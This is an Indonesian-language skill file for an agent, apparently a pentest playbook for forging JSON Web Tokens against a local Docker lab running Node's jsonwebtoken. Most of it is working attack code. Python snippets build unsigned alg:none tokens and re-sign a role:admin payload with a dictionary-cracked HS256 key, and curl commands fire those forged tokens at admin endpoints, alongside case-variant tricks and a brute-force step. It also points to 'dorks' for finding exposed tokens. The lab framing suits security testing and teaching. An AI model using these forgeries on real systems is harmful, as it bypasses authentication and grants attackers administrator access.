---
name: hx-poc-jwt-bypass
description: 'Use when JWT bisa dipalsukan: alg none atau kunci lemah.'
version: 1.1.0
author: kurasi-hermes
license: MIT
category: security
tags: ["jwt", "alg-none", "hs256", "jsonwebtoken", "auth-bypass"]
triggers: ["JWT alg none diterima", "kunci HS256 lemah", "jsonwebtoken verifikasi longgar", "role admin dari token palsu"]
dependencies: ["docker", "curl", "python3", "node:20-alpine"]
metadata:
  hermes:
    category: security
    tags: [jwt, alg-none, hs256, jsonwebtoken, auth-bypass]
    related_skills: [hx-oauth-token-flow-uji, hx-poc-idor-bola]
---

# JWT bypass — alg:none dan kunci HMAC lemah

Dua jalur pemalsuan token yang paling sering muncul di aplikasi Node: server mempercayai `alg` dari
header sehingga token `none` diterima tanpa tanda tangan, dan kunci HS256 diambil dari kamus sehingga
payload apa pun bisa ditandatangani ulang. Bukti sah: **klaim palsu (`role:admin`) diterima server dan
endpoint admin terbuka**, bukan sekadar token bisa di-decode.

Lingkungan: Docker lokal (`node:20-alpine`, `jsonwebtoken` 9.0.3). Tanpa dana, tanpa akun. Acuan 2026
(CVE-2015-9235 alg none, CVE-2022-23540 default algoritma tidak aman; lihat `provenance.md`).

## When to use

- Token JWT terlihat di cookie/header/`localStorage`, payload memuat `role`/`is_admin`/`sub`.
- Server memakai `jwt.decode()` untuk memutuskan algoritma, atau `algorithms` diambil dari header token.
- Kunci HS256 pendek/mirip kamus (`secret`, `jwt123`, nama perusahaan) — bisa dipecah offline.
- Butuh bukti eskalasi hak akses, bukan sekadar "token bisa diubah".

Bukan untuk: JWT kedaluwarsa biasa, `kid` path traversal, atau RS256→HS256 confusion (skill terpisah).

## Prasyarat

- Docker + image `node:20-alpine`; lab `jwtlab` di `~/.hermes/labs/jwt-lab`, port `:8884`
  (lihat `references/lab-jwtlab.md`).
- `curl`, `python3` (untuk base64url + brute kamus kecil; hashcat/john tidak wajib).
- Token sah milik akun rendah sebagai bahan (login/register sendiri).

## Prosedur

1. Rekam baseline: ambil token akun rendah, simpan, dan cek endpoint admin tanpa eskalasi.
```bash
T=http://127.0.0.1:8884
curl -s -X POST $T/login -H 'content-type: application/json' -d '{"user":"budi"}' | jq -r .token > /tmp/user.tok
curl -s -o /dev/null -w 'flag=%{http_code}\n' $T/admin/flag -H "Authorization: Bearer $(cat /tmp/user.tok)"
```
Hasil yang diharapkan: `403` (tanda tangan sah, role kurang) — bukan `401`.
2. Dekode header tanpa verifikasi untuk melihat `alg` dan bentuk klaim.
```bash
cut -d. -f1 /tmp/user.tok | base64 -d 2>/dev/null; echo
cut -d. -f2 /tmp/user.tok | base64 -d 2>/dev/null; echo
```
3. Buat token `alg:none` dengan klaim admin. Wajib tetap tiga bagian (titik penutup, tanda tangan kosong).
```bash
python3 - <<'PY' > /tmp/none.tok
import base64, json
b=lambda o: base64.urlsafe_b64encode(json.dumps(o,separators=(',',':')).encode()).rstrip(b'=').decode()
print(b({"alg":"none","typ":"JWT"})+"."+b({"sub":"penyusup","role":"admin"})+".")
PY
cat /tmp/none.tok
```
4. Tembak endpoint longgar (yang memakai `alg` dari header) lalu endpoint ketat sebagai pembanding.
```bash
curl -s -w ' [%{http_code}]\n' $T/admin/panel -H "Authorization: Bearer $(cat /tmp/none.tok)"
curl -s -w ' [%{http_code}]\n' $T/admin/flag  -H "Authorization: Bearer $(cat /tmp/none.tok)"
```
`200` + flag di panel = bypass. `401` di endpoint ketat itu normal (kontrol negatif, bukan kegagalan).
5. Bila `none` ditolak, uji varian kapital (`None`, `NONE`) — perbandingan literal sering case-sensitive.
```bash
sed 's/"alg":"none"/"alg":"None"/' /tmp/none.tok > /tmp/none2.tok
curl -s -w ' [%{http_code}]\n' $T/admin/panel -H "Authorization: Bearer $(cat /tmp/none2.tok)"
```
6. Pecah kunci HS256 dengan kamus kecil (urut: nama app, kata umum, pola `secret+angka`).
```bash
python3 brute.py "$(cat /tmp/user.tok)"     # salin dari references/lab-jwtlab.md
```
7. Tandatangani ulang payload admin dengan kunci hasil pecah, lalu buktikan di endpoint ketat.
```bash
python3 - <<'PY' > /tmp/forge.tok
import base64, hashlib, hmac, json
k=b"secret123"
b=lambda o: base64.urlsafe_b64encode(json.dumps(o,separators=(',',':')).encode()).rstrip(b'=').decode()
h=b({"alg":"HS256","typ":"JWT"}); p=b({"sub":"penyusup","role":"admin"})
s=base64.urlsafe_b64encode(hmac.new(k,f"{h}.{p}".encode(),hashlib.sha256).digest()).rstrip(b'=').decode()
print(f"{h}.{p}.{s}")
PY
curl -s -w ' [%{http_code}]\n' $T/admin/flag -H "Authorization: Bearer $(cat /tmp/forge.tok)"
```
8. Simpan trio bukti: token palsu, respons `200` berisi data admin, dan kunci yang cocok. Catat juga
   percobaan dengan kunci salah (`secret124`) yang harus `401`.

## Kriteria bukti

- Klaim `role:admin` dari token palsu diterima server: respons `200` + data/flag admin.
- Kunci HS256 benar-benar ditemukan (bukan ditebak): ada keluaran pencocokan + jumlah percobaan.
- Verifikasi ulang dengan kunci salah menghasilkan `401` (kontrol negatif), membuktikan tanda tangan diuji.
- Token `none` memakai tiga bagian dan tanda tangan kosong; bukan token sah yang diedit sebagian.
- Bila endpoint ketat menolak `none`, tetap laporkan dua jalur terpisah — jangan campur jadi satu klaim.

## Jebakan

- `jsonwebtoken` ≥9 menolak `none` pada `verify(t, secret)` polos; pola rentan justru `decode()` untuk
  memilih algoritma atau `algorithms` dari header. Jangan simpulkan "library aman" hanya dari versi baru.
- Perbandingan `alg` sering literal: `None`/`NONE` gagal bila kode mengecek `=== 'none'`. Uji ketiganya.
- Token tanpa bagian ketiga (`h.p`) membuat `decode(t,{complete:true})` mengembalikan `null` → `401`.
- `exp` hanya diperiksa kalau ada; token palsu tanpa `exp` berlaku selamanya — jangan heran bila diterima.
- `401` vs `403`: `403` berarti tanda tangan lolos tapi role kurang (jalur kunci lemah), `401` berarti
  verifikasi gagal (jalur none). Salah tafsir di sini membuang waktu.
- Base64url tanpa padding: pakai `urlsafe_b64encode` lalu `rstrip('=')`, jangan `b64encode` biasa.
- Kunci bisa bocor lewat endpoint sehat (`/health` yang memuat panjang kunci), source map, atau repo;
  cek dulu sebelum brute buta.
- `jsonwebtoken` membandingkan `alg` case-sensitive pada `algorithms`; kirim `alg` yang dikenal saja.
- `jsonwebtoken` ≤8.5.1: `verify()` tanpa `options.algorithms` default ke `none` (CVE-2022-23540); v9 menolak token unsigned kecuali `algorithms:['none']` disebut eksplisit, dan kunci asimetris ≥2048 bit.

## Verifikasi

- Ulangi langkah 4 dua kali; respons `200` + flag harus identik.
- Kontrol negatif: `secret124` → `401`, dan token user asli → `403` di `/admin/flag`.
- Kontrol negatif none: token `alg:none` ke endpoint ketat → `401`.
- Cocokkan `sub`/`role` pada respons dengan yang ditulis di payload palsu (bukan sisa token lama).
- Simpan 3 baris keluaran asli di `verification.md`; jangan menulis ulang hasil dengan tangan.

## Rujukan

- `references/lab-jwtlab.md` — lab lengkap, `brute.py`, pembersihan.
- `references/dorks.md` — pencarian endpoint/token (≤25 baris).
- `verification.md` — keluaran asli lab (termasuk kontrol negatif).
- `provenance.md` — GHSA-c7hr-j4mj-j2w6 (CVE-2015-9235), CVE-2022-23540, sha data, lisensi.

## Sumber diperiksa

- `https://nvd.nist.gov/vuln/detail/cve-2022-23540` — CVE-2022-23540: jsonwebtoken ≤8.5.1 tanpa `algorithms` default ke `none`; fix 9.0.0 (dibuka 2026-12-21).
- `https://github.com/auth0/node-jsonwebtoken/wiki/Migration-Notes%3A-v8-to-v9` — v9: unsigned token butuh `algorithms:['none']` eksplisit; RSA ≥2048 bit; kunci asimetris tak boleh HMAC (dibuka 2026-12-21).
